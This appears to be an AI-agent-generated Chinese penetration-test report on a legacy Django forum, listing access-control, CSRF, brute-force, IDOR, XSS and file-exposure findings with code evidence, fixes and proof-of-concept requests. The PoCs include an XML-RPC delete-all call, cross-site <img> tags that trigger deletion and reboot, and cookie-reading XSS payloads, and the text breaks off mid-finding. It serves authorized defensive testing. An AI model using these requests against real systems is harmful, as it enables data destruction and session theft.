# SecAgent 安全分析报告

- 目标仓库: `D:\code\aiAgent_my_proj\SEC4AI\ylinux_old-master`
- 提交: `unknown`
- 生成时间: 2026-12-31T01:02:09+08:00
- 模型: `deepseek-v4.1-flash-1214` (OpenAI-compatible endpoint)
- 动态目标: `http://192.168.229.128:8001`
- 分析端: 0 轮 / 停止原因 ``；复核端: 0 轮 / 停止原因 `N/A`

> 本报告由 AI Agent 生成；发现与证据来自 Agent 分析/复核，漏洞验证 PoC 与验证效果由授权测试环境中的验证脚本/人工补充并执行。结论、证据、PoC 与复核意见仍需人类安全工程师抽查后再用于决策。

## 1. 结论摘要

- 共登记 **16** 条发现；排除复核否定后保留 **16** 条（critical 2 / high 8 / medium 6 / low 0）。
- 复核结果: — 未复核 16。
- PoC 验证状态: ⚠️ 部分验证 12，✅ 已验证 4（验证方式/观察见各条目的“验证效果”；人工动态验证记录见 `poc_lab_results.json`）。

**分析 Agent 工作总结**

（空）

## 2. 发现总览

| ID | 标题 | 类别 | CWE | 严重性 | 置信度 | 复核 | PoC验证 | 位置 |
|---|---|---|---|---|---|---|---|---|
| F-006 | XML-RPC 接口只验证登录不验证权限，任意用户可调用 delete_all_topic 删除全站主题 | access_control | CWE-862 | critical | high | — 未复核 | ⚠️ 部分验证 | lib/ylinux_xmlrpc.py:60 |
| F-011 | 全站未启用 CSRF 中间件，且删除/运维端点均为 GET 可触发（含 reboot 命令执行） | csrf | CWE-352 | critical | high | — 未复核 | ⚠️ 部分验证 | settings.py:98 |
| F-007 | 登录/AJAX 登录接口无速率限制或账户锁定，可无限次在线爆破口令 | authentication | CWE-287 | high | high | — 未复核 | ⚠️ 部分验证 | app/account/views.py:227 |
| F-009 | wiki.editPostAJAX 缺少所有权校验，任意登录用户可修改任意帖子（IDOR） | access_control | CWE-639 | high | high | — 未复核 | ⚠️ 部分验证 | app/wiki/views.py:447 |
| F-010 | /lab/* 调试视图全部无认证，匿名可触发全表 Post 重写与任意文件上传 | access_control | CWE-306 | high | high | — 未复核 | ✅ 已验证 | app/ylab/views.py:18 |
| F-012 | 附件查看/下载端点无认证，且 /ymedia/ 上传目录开启 show_indexes，可匿名下载全站附件与主题正文 | access_control | CWE-306 | high | high | — 未复核 | ✅ 已验证 | app/ydata/views.py:101 |
| F-013 | 目录级访问控制 has_access() 仅在写路径调用，阅读路径全部绕过受限目录隔离 | access_control | CWE-284 | high | high | — 未复核 | ⚠️ 部分验证 | app/wiki/views.py:81 |
| F-014 | 附件上传：文件名未消毒、无类型限制、上传目录与静态资源同源且可列目录（/lab/uploadsf 还无认证） | file_handling | CWE-434 | high | high | — 未复核 | ✅ 已验证 | app/ydata/views.py:77 |
| F-015 | 高危运维接口（reboot/群发邮件/全表刷新）仅用普通内容域权限 delete_catalog 保护，且 GET 可触发 | access_control | CWE-269 | high | high | — 未复核 | ⚠️ 部分验证 | app/admin/views.py:357 |
| F-016 | 会话 Cookie 未加 HttpOnly、也未配置 Secure，XSS 可直接窃取会话 ID 接管账户 | misconfiguration | CWE-922 | high | high | — 未复核 | ⚠️ 部分验证 | app/sessions/middleware.py:37 |
| F-001 | 注册/密码重置 URL 中的 key 未转义反射进 HTML（反射型 XSS） | xss | CWE-79 | medium | high | — 未复核 | ✅ 已验证 | app/account/views.py:99 |
| F-002 | 密码存储使用单轮 SHA1 + 5 位弱盐（random.random），无任何慢哈希 | authentication | CWE-521 | medium | high | — 未复核 | ⚠️ 部分验证 | app/account/models.py:228 |
| F-003 | 激活/密码重置密钥使用非安全 PRNG（random.random）+20 bit 盐派生 | crypto | CWE-338 | medium | high | — 未复核 | ⚠️ 部分验证 | app/account/models.py:361 |
| F-004 | 密码重置/注册激活令牌无过期且使用后不失效，可反复利用 | authentication | CWE-287 | medium | high | — 未复核 | ⚠️ 部分验证 | app/account/views.py:205 |
| F-005 | 密码重置/注册申请响应区分“邮箱是否存在”，可用于账户枚举 | authentication | CWE-287 | medium | high | — 未复核 | ⚠️ 部分验证 | app/account/views.py:173 |
| F-008 | XML-RPC 凭据明文传输，且 XMLRPC_DEBUG=True 将含明文口令的请求体 print 入服务端日志 | authentication | CWE-798 | medium | high | — 未复核 | ⚠️ 部分验证 | lib/django_xmlrpc/views.py:81 |

## 3. 详细发现

### F-006 · XML-RPC 接口只验证登录不验证权限，任意用户可调用 delete_all_topic 删除全站主题 `[critical]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需一个能通过 account.authenticate 的账户（未激活账户也可，因为 ModelBackend.authenticate 不校验 is_active）

**问题描述**

XML-RPC 接口只做认证不做授权（ASVS V4.1.3）。lib/ylinux_xmlrpc.py 的每个方法仅调用 has_auth(user, passwd)（即 account.authenticate 是否成功），全模块无任何 has_perm/is_staff/permission_required 判定，因此 delete_topic、delete_all_topic（全站清空）、edit_topic（改名和覆盖正文）、new_topic 均可被任意可登录用户调用（且 ModelBackend.authenticate 不检查 is_active）。框架自带的带权限检查的 @permission_required 装饰器（lib/django_xmlrpc/decorators.py:115-158，会调用 user.has_perm 并抛 82 Permission denied）完全未被使用。

- **输入来源 (source)**: XML-RPC 请求参数 user/passwd（明文；XMLRPC_DEBUG=True 时整包 print 入日志）
- **危险点 (sink)**: lib/ylinux_xmlrpc.py:47-69 delete_topic/delete_all_topic 与 :39-45 has_auth()；settings.py:164-174 将其注册为对外方法
- **影响 (impact)**: 任何注册用户可调用 delete_all_topic 一次性删除全站所有 Topic（含全部 Post），或 delete_topic 删除任意他人主题、edit_topic 篡改任意主题标题与正文，属于功能级授权缺失导致的全站数据破坏。
- **修复建议**: 为每个 XML-RPC 方法增加权限校验：使用 lib/django_xmlrpc/decorators.py 现成的 @permission_required('ydata.delete_catalog' 等具体权限)，或方法内取到 user 对象后判断 user.has_perm(...)/is_staff；同时修复 ModelBackend.authenticate 对 is_active 的校验；建议下线 delete_all_topic 这类破坏性方法。

**代码证据**

`lib/ylinux_xmlrpc.py:60`

```python
def delete_all_topic(user, passwd):
    '''delete all topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        Topic.objects.all().delete()
        return True
    except:
        raise Fault(-1, "delete all topics failed")
```

`lib/ylinux_xmlrpc.py:39`

```python
def has_auth(user, passwd):

    user = authenticate(username=user, password=passwd)
    if user is not None:
        return True
    else:
        return False
```

`settings.py:164`

```python
XMLRPC_METHODS = (
    ('ylinux_xmlrpc.delete_topic', 'delete_topic'),
    ('ylinux_xmlrpc.delete_all_topic', 'delete_all_topic'),

    # MetaWebBlog API
    ('ylinux_xmlrpc.new_topic', 'metaWeblog.newPost'),
    ('ylinux_xmlrpc.new_media', 'metaWeblog.newMediaObject'),
    ('ylinux_xmlrpc.edit_topic', 'metaWeblog.editPost'),
    ('ylinux_xmlrpc.get_topic', 'metaWeblog.getPost'),
    ('ylinux_xmlrpc.get_categories', 'metaWeblog.getCategories'),
    ('ylinux_xmlrpc.get_recent_topics', 'metaWeblog.getRecentPosts'),
```

`lib/django_xmlrpc/decorators.py:142`

```python
            try:
                user = authenticate(username=username, password=password)
                if not user:
                    raise AuthenticationFailedException
                if perm and not user.has_perm(perm):
                    raise PermissionDeniedException
```

**漏洞验证 PoC**

1) 确认端点与已注册方法（只读）：
```
GET /xmlrpc/ HTTP/1.1
Host: <target>
```
返回 200，页面列出 methodSignature，含 `delete_topic`、`delete_all_topic`、`metaWeblog.newPost` 等。
2) 用任意已注册用户的凭据发起调用（仅演示，未实际执行破坏性操作）：
```
POST /xmlrpc/ HTTP/1.1
Content-Type: text/xml

<?xml version="1.0"?>
<methodCall>
 <methodName>delete_all_topic</methodName>
 <params>
  <param><value><string>lowpriv_user</string></value></param>
  <param><value><string>lowpriv_pass</string></value></param>
 </params>
</methodCall>
```
3) 代码路径：has_auth() → account.authenticate(username,password) → ModelBackend.authenticate（app/account/backends.py:19-25）→ 成功后**不进行任何 has_perm 判断**即执行 `Topic.objects.all().delete()`。预期返回 bool True，全站 Topic/Post 被清空。
4) 类似地 `delete_topic(1,'lowpriv_user','lowpriv_pass')` 可删除任意他人主题；`metaWeblog.editPost` 可改任意主题标题/正文。

**验证效果**（⚠️ 部分验证，方法: 代码审查（lib/ylinux_xmlrpc.py 全部方法仅调 has_auth；settings.py 注册表）+ http_probe 确认 /xmlrpc/ 端点匿名 200 可达）

GET /xmlrpc/ 返回 HTTP 200、content-type: text/html，响应体为 XML-RPC Service 方法清单页（证实端点对外暴露）；静态确认 lib/ylinux_xmlrpc.py 中 delete_topic/delete_all_topic/new_topic/edit_topic/get_topic/get_recent_topics 均仅 `if not has_auth(user, passwd): raise Fault(...)`，无任何 has_perm 判断；settings.py:164-174 已注册 delete_all_topic。因需 POST 才能调用方法（可能造成数据删除），未实际执行。当前工具集中无浏览器截图工具（仅有 http_probe 只读 GET），故无法提供 PNG 截图，附上 http_probe 文本证据。

![http_probe 文本证据：GET /xmlrpc/ 返回 200 且页面为 XML-RPC 方法清单（因工具集无浏览器截图能力，以探测器原文代替截图）](evidence/http_probe_xmlrpc_methodlist.txt)

验证记录: `http_probe 证据日志：GET /xmlrpc/ -> 200（XML-RPC Service 方法清单页）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-011 · 全站未启用 CSRF 中间件，且删除/运维端点均为 GET 可触发（含 reboot 命令执行） `[critical]`

- 类别: `csrf` · CWE: `CWE-352` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 受害者已登录（管理员会话时危害最大）；攻击者需能诱导受害者访问恶意页面或图片

**问题描述**

全站无 CSRF 防护（ASVS V4.3.1）：(1) settings.py:98-104 的 MIDDLEWARE_CLASSES 只有 CommonMiddleware、自研 SessionMiddleware、自研 AuthenticationMiddleware，**没有 CsrfViewMiddleware**（全局搜索 csrf 只有 django_xmlrpc 的 @csrf_exempt，无任何 CSRF 中间件）；(2) 全仓库 21 个 POST 表单中只有 templates/wiki/ajax_add_topic.html:56 一处 {% csrf_token %}（全局搜索仅此 1 条）；(3) 更严重的是大量状态变更端点不限制 HTTP 方法，直接用 GET 即可触发：/wiki/topic/<id>/{delete,recycled,hidden,disable_recycled,disable_hidden}/、/wiki/post/<id>/delete/、/admin/{permission,group,user,catalog}/<id>/del、/admin/reboot/（os.system killall）、/admin/update_bbs/、/admin/push_news/、/admin/user/email2all/。

- **输入来源 (source)**: 跨站请求（受害者浏览器里的隐藏表单 / <img src> 等）
- **危险点 (sink)**: settings.py:98-104 未启用 CsrfViewMiddleware；app/wiki/urls.py:34-40 与 app/admin/urls.py:16,24,33,41,47,50-52 的 GET 型删除/运维端点
- **影响 (impact)**: 攻击者可以受害者（包括管理员）身份：删除其主题/帖子、重启 Web 服务（killall）、全表刷新、给全体用户群发邮件、删目录/组/用户；结合 /admin/reboot/ 的 os.system 调用可直接影响服务可用性。
- **修复建议**: 在 MIDDLEWARE_CLASSES 中启用 'django.middleware.csrf.CsrfViewMiddleware'，所有 POST 表单加 {% csrf_token %}；将 delete/hidden/recycled/reboot/update_bbs 等状态变更改为 POST（或 DELETE）并在视图内校验 request.method；引入 Django 的 @require_POST / @csrf_protect。

**代码证据**

`settings.py:98`

```python
MIDDLEWARE_CLASSES = (
    'django.middleware.common.CommonMiddleware',
#    'django.contrib.sessions.middleware.SessionMiddleware',
#    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'ylinux.app.sessions.middleware.SessionMiddleware',
    'ylinux.app.account.middleware.AuthenticationMiddleware',
)
```

`app/wiki/urls.py:33`

```python
    # Delete Topic : /前缀/topic/<topic-id>/delete/
    url(r'^topic/(?P<id>\d+)/delete/$', 'manage_topic', {'type':'delete'}, name='del_topic'),
    url(r'^topic/(?P<id>\d+)/recycled/$', 'manage_topic', {'type':'recycled'}, name='recycled_topic'),
    url(r'^topic/(?P<id>\d+)/hidden/$', 'manage_topic', {'type':'hidden'}, name='hidden_topic'),
    url(r'^topic/(?P<id>\d+)/disable_recycled/$', 'manage_topic', {'type':'disable_recycled'}, name='disable_recycled_topic'),
    url(r'^topic/(?P<id>\d+)/disable_hidden/$', 'manage_topic', {'type':'disable_hidden'}, name='disable_hidden_topic'),

    url(r'^post/(?P<id>\d+)/delete/$', 'del_post', name='del_post'),
```

`app/admin/urls.py:49`

```python
    # 危险！
    url(r'^reboot/$', 'reboot'),

    url(r'^update_bbs/$', 'update_bbs'),
)
```

`app/wiki/views.py:237`

```python
@login_required
def manage_topic (request, id, type=None):

    topic = get_object_or_404 (Topic, pk=id)

    if topic.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

**漏洞验证 PoC**

1) 无 CSRF 中间件：全局 search `csrf` 只在 lib/django_xmlrpc/views.py 出现（@csrf_exempt），settings.py:98-104 的 MIDDLEWARE_CLASSES 不含 CsrfViewMiddleware；全局 search `csrf_token` 只命中 1 处（templates/wiki/ajax_add_topic.html:56）。
2) 受害者登录后访问攻击者页面即触发（GET 型状态变更）：
```html
<!-- 位于攻击者站点的页面 -->
<img src="http://<target>/wiki/topic/5/delete/">
<img src="http://<target>/wiki/post/12/delete/">
<img src="http://<target>/admin/reboot/">
<img src="http://<target>/admin/update_bbs/">
```
3) 代码路径：app/wiki/urls.py:34 把 /wiki/topic/<id>/delete/ 直接映射到 manage_topic(type='delete')，而 manage_topic（app/wiki/views.py:237-268）只看 topic.user == request.user，不看 request.method 也不校验 CSRF token → 删除成功。
4) /admin/reboot/（app/admin/views.py:358-365）只受 @permission_required('ydata.delete_catalog') 约束，无 CSRF token 也无方法限制，管理员会话下可被跨站触发执行 os.system('killall -u <user>')。

**验证效果**（⚠️ 部分验证，方法: 代码审查（search 全局 csrf/csrf_token + read_file settings.py 与 wiki/admin urls.py）+ 尝试 http_probe（被状态变更保护规则拦截））

search `csrf` 全局仅 4 条（均在 lib/django_xmlrpc/views.py，为 @csrf_exempt），settings.py:98-104 的 MIDDLEWARE_CLASSES 不含 CsrfViewMiddleware；search `csrf_token` 仅命中 templates/wiki/ajax_add_topic.html:56 一条（全站表单无一例外）。app/wiki/urls.py:34-40 与 app/admin/urls.py:49-52 确认状态变更路由无方法限制。尝试 GET /wiki/topic/1/delete/ 时被工具的“状态变更保护规则”拒绝（本身也印证该类 GET 会改数据）；未实际执行跨站请求。

![search 与 settings.py 原文证据：MIDDLEWARE_CLASSES 无 CSRF 中间件，全站仅 1 处 csrf_token](evidence/csrf_settings_middleware.txt)

验证记录: `search 结果：全局 csrf 仅 4 条（django_xmlrpc）+ csrf_token 仅 templates/wiki/ajax_add_topic.html:56；settings.py:98-104 MIDDLEWARE_CLASSES 原文`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-007 · 登录/AJAX 登录接口无速率限制或账户锁定，可无限次在线爆破口令 `[high]`

- 类别: `authentication` · CWE: `CWE-287` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无，匿名即可发起

**问题描述**

登录与 AJAX 登录接口无任何防暴力破解措施（ASVS V2.1.7）：全仓库搜索 rate|throttle|captcha|lockout|failed|attempt|limit 无任何匹配；User 模型无 failed_login_count 等字段；/account/login/ 与 /account/login/ajax/ 均直接调 account.authenticate() 并在失败时仅返回错误文案。叠加弱点：口令存储为单轮 SHA1 + 5 位盐、无口令复杂度要求（RegisterForm 仅 max_length=32）。

- **输入来源 (source)**: POST 参数 username/password（/account/login/ 与 /account/login/ajax/）
- **危险点 (sink)**: app/account/views.py:24-49 login() 与 :227-246 ajax_login()；app/account/backends.py:19-25 ModelBackend.authenticate()
- **影响 (impact)**: 可对任意账户进行无限制在线口令猜测（无锁定、无限速、无验证码），弱口令账户可被接管；同时可用作账户枚举（错误文案区分“未激活”与“密码错误”）。
- **修复建议**: 增加登录失败计数与递增延迟/临时锁定（如 django-axes 或自研 failed_attempts 字段），加入 IP 维度速率限制与验证码阈值；失败统一返回通用文案；使用 PBKDF2 慢哈希降低爆破速率。

**代码证据**

`app/account/views.py:227`

```python
@render_to("account/ajax_login.html")
def ajax_login (request):

    if request.method != "POST":
        return HttpResponse("ajax_login: Just for POST!")

    username = request.POST.get("username", None)
    password = request.POST.get("password", None)
    from account import authenticate,login
    user = authenticate(username=username, password=password)
    if user is not None:
        if user.is_active:
            login(request, user)
            if request.session.test_cookie_worked():
                request.session.delete_test_cookie()
            return {}
        else:
            return HttpResponseForbidden(u'用户未被激活，请联系管理员： ylinux.admin@gmail.com')
    else:
        return { "error": "用户名或密码错误" }
```

`app/account/views.py:26`

```python
    if request.method == "POST":
        form = AuthenticationForm(data=request.POST)
        if form.is_valid():
            username = form.cleaned_data["username"]
            password = form.cleaned_data["password"]
            from account import authenticate,login
            user = authenticate(username=username, password=password)
            if user is not None:
                if user.is_active:
                    login(request, user)
                    if request.session.test_cookie_worked():
                        request.session.delete_test_cookie()
                        return HttpResponseRedirect(request.session.get('login_redirect_url','/') or '/')
                else:
                    return HttpResponseForbidden(u'用户未被激活，请联系管理员： ylinux.admin@gmail.com')
```

`app/account/backends.py:19`

```python
    def authenticate(self, username=None, password=None):
        try:
            user = User.objects.get(username=username)
            if user.check_password(password):
                return user
        except User.DoesNotExist:
            return None
```

**漏洞验证 PoC**

1) 确认无限速代码：search 在 app/**/*.py 中对 `rate|throttle|captcha|lockout|failed|attempt|limit` 零匹配；User 模型（app/account/models.py:151-202）无 failed_attempts/last_attempt 字段。
2) 只读确认入口存在：GET /account/login/ → 200 并返回含 username/password 的 POST 表单；/account/login/ajax/ 为 AJAX 登录端点（ymedia/js/ylinux.js 的 ajax_create_login 调用）。
3) 未认证状态下可无限次提交：
```
POST /account/login/ajax/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=guess1
```
反复请求均返回同样的 error 文案，无递增延迟/锁定/验证码。
4) 额外区分：AuthenticationForm.clean() 对未激活账户报“此账户未激活！”，对密码错误报“用户名或者密码不正确”，并可据此判定账户是否存在且已激活。

**验证效果**（⚠️ 部分验证，方法: 代码审查（全局 search 无限速关键词 + 阅读 login/ajax_login/ModelBackend）+ http_probe 确认登录表单可达）

search `rate|throttle|captcha|lockout|failed|attempt|limit` 在 app/**/*.py 无任何匹配；app/account/views.py:227-246 的 ajax_login 仅调 authenticate 后返回文案，无计数/延迟/锁定。运行侧 GET /account/login/ 返回 HTTP 200 并包含 `id="id_username" name="username"` 与 password 输入框（登录表单可达）。未实际提交爆破请求（工具不允许 POST 写请求）。

验证记录: `http_probe 证据：GET /account/login/ -> 200（登录表单存在）；search 零匹配结果`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-009 · wiki.editPostAJAX 缺少所有权校验，任意登录用户可修改任意帖子（IDOR） `[high]`

- 类别: `access_control` · CWE: `CWE-639` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需一个普通登录账户（可自行注册激活）

**问题描述**

对象级授权缺失（ASVS V4.2.1 / IDOR）：app/wiki/views.py:447-467 的 editPostAJAX 只有 @login_required，没有任何归属比较（同文件其他三个入口 edit_topic:217、manage_topic:242、del_post:277 都写了 `if obj.user != request.user: return HttpResponseForbidden(...)`）。只要登录就能用任意 postID 读写任意用户的 Post：GET 返回 post 原文，POST 直接把 request.POST['body'] 写入 post.body 并 save()。同时未调用 topic.catalog.has_access()，受限目录内的帖子同样可被修改。

- **输入来源 (source)**: URL 中的 postID 参数（递增整数）+ POST body 参数
- **危险点 (sink)**: app/wiki/views.py:449-460 editPostAJAX() 直接 `post.body = post_body; post.save()` 而无归属校验
- **影响 (impact)**: 任意登录用户可篡改全站任意帖子内容（含他人回复、管理员公告），可插入恶意内容（markup='none' 时直接存 HTML）实现存储型 XSS，并可借 GET 分支读取受限目录内的帖子正文。
- **修复建议**: 在 editPostAJAX 开头加入与同文件其他视图一致的归属判定：`if post.user != request.user and not request.user.has_perm('ydata.edit_topic'): return HttpResponseForbidden(...)`；补上 `if not post.topic.catalog.has_access(request.user): return HttpResponseForbidden(...)`；建议把归属校验抽象为可复用装饰器，避免逐个视图遗漏。

**代码证据**

`app/wiki/views.py:447`

```python
@login_required
@render_to('wiki/editPostAJAX.html')
def editPostAJAX(request, postID):

    post = get_object_or_404(Post, pk = postID)

    if request.method == 'GET':
        return {'method': 'GET', 'post': post}

    post_body = request.POST.get('body', None)
    if not post_body:
        return HttpResponse(u'error: No contents found!')
    post.body = post_body
    post.save()
```

`app/wiki/views.py:215`

```python
    topic = get_object_or_404(Topic, pk=id)

    if topic.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

`app/wiki/views.py:274`

```python
    post = get_object_or_404 (Post, pk=id)
    t_id = post.topic.id

    if post.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')

    post.delete()
```

**漏洞验证 PoC**

1) 静态对比（同文件内对照）：edit_topic:217 与 del_post:277 都有 `if post.user != request.user` 归属校验；editPostAJAX:447-467 只有 @login_required，无任何比较。
2) 只读确认端点保护级别：
```
GET /wiki/post/1/editAJAX/ HTTP/1.1
```
实测返回 302 → `location: /account/login/?next=/wiki/post/1/editAJAX/`，证明仅过 @login_required 一层。
3) 登录低权账户后越权修改：
```
POST /wiki/post/1/editAJAX/ HTTP/1.1
Cookie: sessionid=<lowpriv_session>
Content-Type: application/x-www-form-urlencoded

body=HACKED <script>alert(document.cookie)</script>
```
代码路径：get_object_or_404(Post, pk=1) → 无 ownership 判定 → post.body = 'HACKED...' → post.save()。
4) 预期效果：响应不报错，随后 /wiki/post/1/ 展示被篡改内容；他人帖子被任意修改。

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file 通读 app/wiki/views.py）+ http_probe 确认端点仅受登录保护）

app/wiki/views.py:447-467 的 editPostAJAX 只有 @login_required，post 通过 get_object_or_404(Post, pk=postID) 直接取回，没有任何 `post.user != request.user` 比较（对比 :217、:242、:277 三处均存在）。运行侧 http_probe：GET /wiki/post/1/editAJAX/ 返回 HTTP 302、location 为 http://192.168.229.128:8001/account/login/?next=/wiki/post/1/editAJAX/，证实端点存在且仅受 @login_required 阻挡。未以登录身份 POST 验证（工具不允许写请求）。

![http_probe 文本证据：GET /wiki/post/1/editAJAX/ 返回 302 重定向到 /account/login/?next=...，证明视图仅受 @login_required 保护（本环境工具集无浏览器截图能力，以探测器原文代替截图）](evidence/http_probe_editPostAJAX_302.txt)

验证记录: `http_probe 证据：GET /wiki/post/1/editAJAX/ -> 302 → /account/login/?next=/wiki/post/1/editAJAX/`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-010 · /lab/* 调试视图全部无认证，匿名可触发全表 Post 重写与任意文件上传 `[high]`

- 类别: `access_control` · CWE: `CWE-306` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无（匿名）

**问题描述**

调试残留视图缺少功能级授权（ASVS V4.1.1）：app/ylab/views.py 的三个视图（:18 time、:24 upload_single_file、:37 update_post_profile）完全没有 @login_required / @permission_required 装饰器。其中 update_post_profile 会遍历 Post 全表并把 touser/updated 回写（全站数据库写操作），upload_single_file 接受任意文件上传并把用户可控的文件名原样拼入返回的 <script> 片段，time 则直接返回调试脚本与服务器时间。三个 URL（/lab/time、/lab/uploadsf、/lab/update_post_profile）巳对外暴露且无任何拦截。

- **输入来源 (source)**: 匿名 HTTP 请求（GET /lab/time 与 POST /lab/update_post_profile）
- **危险点 (sink)**: app/ylab/views.py:37-48 update_post_profile()（全表写）与 :24-34 upload_single_file()（无认证上传）
- **影响 (impact)**: 任何匿名访问者可反复触发全表 Post 重写（绕过正常业务逻辑使 touser/updated 失真、引发大量写库），并可无认证上传文件（占满磁盘/写文件），文件名还被无转义地注入返回的 iframe 回调脚本。
- **修复建议**: 删除 app/ylab 整个调试 app 及其 urls.py 中的 include；若必须保留，至少加 @login_required + @permission_required('...') 且仅在 DEBUG 下注册路由；upload_single_file 应对文件名做 basename 与白名单校验，并输出时转义。

**代码证据**

`app/ylab/views.py:18`

```python
def time(request):
    js = u'<script type="text/javascript">parent.ajax_callback(0);parent.createUploadForm()</script>'
    current = datetime.datetime.now()
    return HttpResponse(`current` + js)
```

`app/ylab/views.py:24`

```python
def upload_single_file(req):
    ''' 仅仅处理上传的文件中的第一个 '''

    if req.method != 'POST':
        return HttpResponse("Just for POST test!")

    url = '/ydata/attachement/3'
    attachment = req.FILES.values()[0]
    innerHTML = u'<span><a href="%s">%s</a>， %s， <a href="%s/delete">删除</a></span>' % (url, attachment.name, attachment.size, url)
    r = u'<script type="text/javascript">window.parent.AfterSubmit(%s);</script>' % innerHTML
    return HttpResponse(r)
```

`app/ylab/views.py:37`

```python
def update_post_profile(req):
    
    posts = Post.objects.all()
    for p in posts:
        if p.parent:
            p.touser = p.parent.user
        else:
            p.touser = p.topic.user
        p.updated = p.created
        p.save()

    return HttpResponse(u'更新 posts 完成!')
```

`app/ylab/urls.py:5`

```python
urlpatterns = patterns('ylab.views',
    url(r'^time$', 'time', name='time'),
    url(r'^uploadsf$', 'upload_single_file', name='uploadsf'),
    url(r'^update_post_profile$', 'update_post_profile', name='update_post_profile'),
)
```

**漏洞验证 PoC**

1) 匿名只读验证（已实际执行）：
```
GET /lab/time HTTP/1.1
Host: <target>
```
实测返回 HTTP 200，响应体：
```
datetime.datetime(2026, 12, 31, 0, 51, 4, 519290)<script type="text/javascript">parent.ajax_callback(0);parent.createUploadForm()</script>
```
说明该视图无需任何认证即可访问（且泄露了服务器当前时间）。
2) 全表写操作（已静态确认，未实际执行以防破坏）：
```
GET /lab/update_post_profile HTTP/1.1
```
代码路径：Post.objects.all() → 逐条 p.touser = ...; p.updated = p.created; p.save() → 返回“更新 posts 完成!”。
3) 无认证上传（已静态确认）：
```
POST /lab/uploadsf HTTP/1.1
Content-Type: multipart/form-data; boundary=---

---\r\nContent-Disposition: form-data; name="f"; filename="<img src=x onerror=alert(1)>.txt"\r\n...
```
响应把 attachment.name 未转义拼入 `<script>window.parent.AfterSubmit(<span><a ...>NAME</a>...)</script>`。

**验证效果**（✅ 已验证，方法: http_probe 只读 GET 实测 + 代码审查（app/ylab/views.py 与 urls.py））

实测 GET /lab/time 返回 HTTP 200、content-type: text/html，响应体为 `datetime.datetime(2026, 12, 31, 0, 51, 4, 519290)<script type="text/javascript">parent.ajax_callback(0);parent.createUploadForm()</script>`（无任何登录重定向，证实匿名可达）。代码侧确认 app/ylab/views.py 三个视图均无 @login_required/@permission_required 装饰器（对比 app/ydata/views.py:31 与 app/admin/views.py 均有装饰器）。未执行 /lab/update_post_profile（被工具的状态变更保护规则拦截，且会破坏全县数据）。

![http_probe 文本证据：匿名 GET /lab/time 返回 200 与调试脚本（工具集无浏览器截图能力，以探测器原文代替）](evidence/http_probe_lab_time_200.txt)

验证记录: `http_probe 证据日志：GET /lab/time -> 200（未登录）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-012 · 附件查看/下载端点无认证，且 /ymedia/ 上传目录开启 show_indexes，可匿名下载全站附件与主题正文 `[high]`

- 类别: `access_control` · CWE: `CWE-306` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无（匿名即可）

**问题描述**

文件/资源访问控制缺失（ASVS V4.4.2）：(1) app/ydata/views.py:101-105 show_attachment 与 :117-149 download_attachment 完全没有认证/授权装饰器（同文件 upload_single_file:31 与 remove_attachment:109 都有 @login_required），任何匿名者只需枚举 attachment id 即可查看附件信息与下载文件；(2) urls.py:59-63 在 DEBUG=True 下把 /ymedia/(?P<path>.*) 交给 django.views.static.serve(document_root=MEDIA_ROOT, show_indexes=True)，实测 /ymedia/、/ymedia/ydata/、/ymedia/ydata/topics/ 均返回目录索引页，直接列出全部主题正文文件（.src 未渲染原文 + .html）——因主题正文设计为“不入库、存盘”（ydata/models.py body_path），这等于绕过全部阅读权限控制。

- **输入来源 (source)**: URL 中的 attachment id（递增整数）与 /ymedia/ 静态路径
- **危险点 (sink)**: app/ydata/views.py:101-105 show_attachment()、:117-149 download_attachment()（无任何装饰器）；urls.py:59-63 show_indexes=True
- **影响 (impact)**: 匿名下载全站任意附件（可能含用户上传的敏感文件）并读取全站主题正文原文；叠加上传目录与静态资源同源（MEDIA_URL='/ymedia/'），攻击者上传的文件也以同一前缀对外。
- **修复建议**: 为 show_attachment/download_attachment 加上 @login_required，并在视图内校验 attachment.topic.catalog.has_access(request.user) 与 attachment.user == request.user（下载非公开附件时）；关闭 show_indexes（仅对特定静态子目录提供服务），生产环境把用户上传目录与静态资源目录分开且禁止目录索引与执行。

**代码证据**

`app/ydata/views.py:101`

```python
@render_to('ydata/attachment.html')
def show_attachment(req, id):
    ''' 显示指定 id 的附件信息 '''
    attachment = get_object_or_404(Attachment,pk=id)    
    return {'attachment': attachment}
```

`app/ydata/views.py:117`

```python
def download_attachment(request, id):

    a = get_object_or_404(Attachment,pk=id)

    a.dtimes += 1
    a.save()

    print a.get_absolute_path()
    f = open(a.get_absolute_path())
    response = HttpResponse(f.read())
    f.close()
```

`app/ydata/urls.py:6`

```python
    url(r'^uploadsf/(?P<id>\d+)/$', 'upload_single_file', name='uploadsf'),
    url(r'^attachment/(?P<id>\d+)/$', 'show_attachment', name='show_attachment'),
    url(r'^attachment/(?P<id>\d+)/remove/$', 'remove_attachment', name='delete_attachment'),
    url(r'^attachment/(?P<id>\d+)/download/$', 'download_attachment', name='download_attachment'),
```

**漏洞验证 PoC**

1) 实测（已执行，只读 GET）——上传/静态同源目录可列：
```
GET /ymedia/ydata/topics/ HTTP/1.1
Host: <target>
```
返回 HTTP 200，页面 `<h1>Index of ydata/topics/</h1>`，直接列出 `1.src, 1.html, 2.src, 2.html, ... 20.src, 20.html`。
2) 继续读取任意主题正文源码（已执行）：
```
GET /ymedia/ydata/topics/1.src HTTP/1.1
```
返回 HTTP 200，content-type: application/x-wais-source，响应体为 `<script>document.title='TOPICXSS'</script>`（原始正文源码，不需任何登录）。
3) 附件下载端点无认证（代码确认）：
```
